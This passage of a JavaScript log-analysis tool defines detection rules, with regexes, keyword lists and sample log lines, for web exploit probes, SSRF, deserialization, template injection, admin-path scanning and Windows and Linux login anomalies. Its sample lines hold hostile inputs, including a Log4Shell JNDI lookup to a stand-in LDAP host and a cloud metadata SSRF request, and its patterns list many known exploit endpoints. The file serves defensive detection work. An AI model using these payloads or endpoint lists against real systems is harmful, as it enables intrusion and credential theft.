]\S*type=rau|\/boaform\/|\/hnap1\b|\/gponform\/|\/setup\.cgi\b|\/manager\/html\b|\/jmx-console\b|\/invoker\/(?:jmx|ejb)invokerservlet|\/wls-wsat\/|\/_async\/asyncresponseservice|invokefunction|\/remote\/fgt_lang|\/dana-na\/|\/vpns\/|\/mifs\/|\/sdk\/vimservice|\/nacos\/v1\/|\/jenkins\/script|\/scripttext\b|\/tmui\/login\.jsp|\/mgmt\/tm\/util\/bash|\/global-protect\/|\/api\/jsonws\/invoke|\bxdebug_session_start\b|\/_profiler\/|\/debug\/default\/view|\/wp-json\/wp\/v2\/users|\/\.well-known\/\S*\.php/i,
    keywords: ['${', 'jndi:', '() {', '(){', '/cgi-bin/', 'autodiscover.json', 'proxyshell', 'proxylogon', 'proxynotshell', '_ignition', '/actuator/', '/solr/admin/', '%{', 'ognl', 'class.module.classloader', '/vendor/phpunit/', 'telerik.web.ui', '/boaform/', '/hnap1', '/gponform/', '/setup.cgi', '/manager/html', '/jmx-console', '/invoker/', '/wls-wsat/', '/_async/', 'invokefunction', '/remote/fgt_lang', '/dana-na/', '/vpns/', '/mifs/', '/sdk/vimservice', '/nacos/v1/', '/jenkins/script', '/scripttext', '/tmui/', '/mgmt/tm/', '/global-protect/', '/api/jsonws/', 'xdebug_session_start', '/_profiler/', '/debug/default/view', '/wp-json/wp/v2/users', '/.well-known/'],
    ioc: true,
    examples: [
      '203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET / HTTP/1.1" 200 5 "-" "${jndi:ldap://198.51.100.20:1389/a}"',
      '2026-05-05 00:03:21 W3SVC61 10.0.0.1 POST /Telerik.Web.UI.WebResource.axd type=rau 443 - 203.0.113.9 - - 200 0 0 100 100 5',
    ],
  },
  {
    id: 'ssrf-deserialization',
    category: 'Web attack',
    severity: 'high',
    description: 'Cloud metadata access (SSRF) or serialized-object payload',
    re: /169\.254\.169\.254|metadata\.google\.internal|\/latest\/meta-data|\bgopher:\/\/|\bdict:\/\/|ro0ab[a-z0-9+/]{8}|\bysoserial\b|aaeaaad\/{5}|\bo:\d+:"[^"]+":\d+:\{/i,
    keywords: ['169.254.169.254', 'metadata.google', '/latest/meta-data', 'gopher://', 'dict://', 'ro0ab', 'ysoserial', 'aaeaaad/', 'o:'],
    ioc: true,
    examples: ['203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /proxy?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1" 200 5 "-" "-"'],
  },
  {
    id: 'ssti',
    category: 'Web attack',
    severity: 'medium',
    description: 'Template injection probe (arithmetic inside template braces)',
    re: /\{\{ ?\d+ ?\* ?\d+ ?\}\}|\$\{ ?\d+ ?\* ?\d+ ?\}|<%= ?\d+ ?\*|#\{ ?\d+ ?\* ?\d+/i,
    keywords: ['{{', '${', '<%=', '#{'],
    examples: ['203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /hello?name={{7*7}} HTTP/1.1" 200 5 "-" "-"'],
  },
  {
    id: 'app-route-probe',
    category: 'Web probe',
    severity: 'medium',
    description: 'Application 404 log: request for an admin, config, backup or script path that does not exist',
    re: /(?:the route|controller not found:|page not found:) ["']?\/?(?:admin\b|administrator\b|wp-|\.env|\.git|\.aws|phpmyadmin|pma\b|vendor\/|cgi-bin|backup|config\b|debug\b|telescope|horizon|_ignition|log-viewer|\S*\.(?:php\d?|aspx?|jsp|sql|bak|old|zip|tar|gz|env|ya?ml|ini)\b|\S*(?:\.\.|%2e%2e|%c0%ae))/i,
    keywords: ['the route ', 'controller not found:', 'page not found:'],
    examples: [
      '[2026-10-29 07:08:42] production.INFO: NotFoundHttpException: The route admin/log-viewer/download could not be found. {"request_id":"e70c16f0"}',
      '[2026-10-27 20:10:28] production.INFO: NotFoundHttpException: The route api/%C0%AE%C0%AE%2F..%2F.env.example could not be found.',
    ],
  },
  {
    id: 'web-probe',
    category: 'Web probe',
    severity: 'low',
    scope: 'request',
    description: 'Probe for common admin panels or CMS endpoints',
    re: /\/wp-login\.php|\/xmlrpc\.php|\/wp-admin\/|\/phpmyadmin|\/pma\/|\/myadmin\/|\/adminer(?:\.php)?\b|\/mysqladmin|\/administrator\/index\.php|\/setup\.php|\/install\.php|\/owa\/|\/ecp\/|\/solr\/|\/jenkins\b|\/cgi-bin\//i,
    keywords: ['/wp-login.php', '/xmlrpc.php', '/wp-admin/', '/phpmyadmin', '/pma/', '/myadmin/', '/adminer', '/mysqladmin', '/administrator/index.php', '/setup.php', '/install.php', '/owa/', '/ecp/', '/solr/', '/jenkins', '/cgi-bin/'],
    examples: ['203.0.113.5 - - [08/Nov/2026:02:30:04 +0800] "GET /wp-login.php HTTP/1.1" 404 5 "-" "-"'],
  },

  // ───────────────────── Host logs (Linux / Windows) ─────────────────────
  {
    id: 'linux-auth',
    category: 'Suspicious login',
    severity: 'medium',
    description: 'Root login, sudo abuse or account change in Linux auth logs',
    re: /accepted (?:password|publickey) for root\b|not in sudoers|possible break-in attempt|authentication failure.*\buser=root\b|session opened for user root by \(uid=0\)|command=.*(?:\/bin\/(?:ba)?sh|su -|visudo|passwd root)|new user: name=|new group: name=|password changed for|promiscuous mode/i,
    keywords: ['accepted password for root', 'accepted publickey for root', 'not in sudoers', 'possible break-in', 'authentication failure', 'session opened for user root', 'command=', 'new user: name=', 'new group: name=', 'password changed for', 'promiscuous mode'],
    examples: ['Nov 11 03:14:07 web1 sshd[2211]: Accepted password for root from 203.0.113.77 port 51022 ssh2'],
  },
  {
    id: 'windows-event',
    category: 'Suspicious login',
    severity: 'medium',
    description: 'Sensitive Windows event (log cleared, account/group/service/task created, audit policy changed)',
    re: /<eventid[^>]*>(?:1102|104|4720|4722|4724|4728|4732|4756|4738|7045|4697|4698|4702|4719|4649|1116|1117|5001)<\/eventid>|\bevent ?id[:=\s]+(?:1102|4720|4732|7045|4698|4719)\b/i,
    keywords: ['<eventid', 'eventid', 'event id'],
    examples: ["<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>1102</EventID><TimeCreated SystemTime='2026-11-01T03:14:07.123Z'/></System></Event>"],
  },
  {
    id: 'brute-force-ssh',
    category: 'Brute force',
    severity: 'high',
    aggregate: true,
    threshold: thresholds.bruteForce,
    description: 'Repeated failed SSH / PAM logins from one IP',
    re: /failed password for|invalid user \S+ from|failed publickey for|authentication failure;|failed none for|login incorrect/i,
    keywords: ['failed password for', 'invalid user', 'failed publickey for', 'authentication failure;', 'failed none for', 'login incorrect'],
    examples: [],
  },
  {
    id: 'brute-force-windows',
    category: 'Brute force',
    severity: 'high',
    aggregate: true,
    threshold: thresholds.bruteForce,
    description: 'Repeated failed Windows logons (event 4625) from one IP',
    re: />4625<\/eventid>|an account failed to log on|\bevent ?id[:=\s]+4625\b/i,
    keywords: ['>4625<', 'an account failed to log on', 'eventid', 'event id'],
    examples: [],
  },
];

// Built-in counters that work on parsed web / FTP log fields (not regex rules).
export const builtinAggregates = {
  'web-login-failures': {
    category: 'Brute force',
    severity: 'high',
    threshold: thresholds.webLoginFailures,
    description: 'Many failed requests (400/401/403) to login or token URLs from one IP',
  },
  'ftp-login-failures': {
    category: 'Brute force',
    severity: 'high',
    threshold: thresholds.ftpLoginFailures,
    description: 'Many failed FTP logins (530) from one IP',
  },
  'not-found-flood': {
    category: 'Web probe',
    severity: 'medium',
    threshold: thresholds.notFoundFlood,
    description: 'Very many 404 responses to one IP (directory or vulnerability scanning)',
  },
};
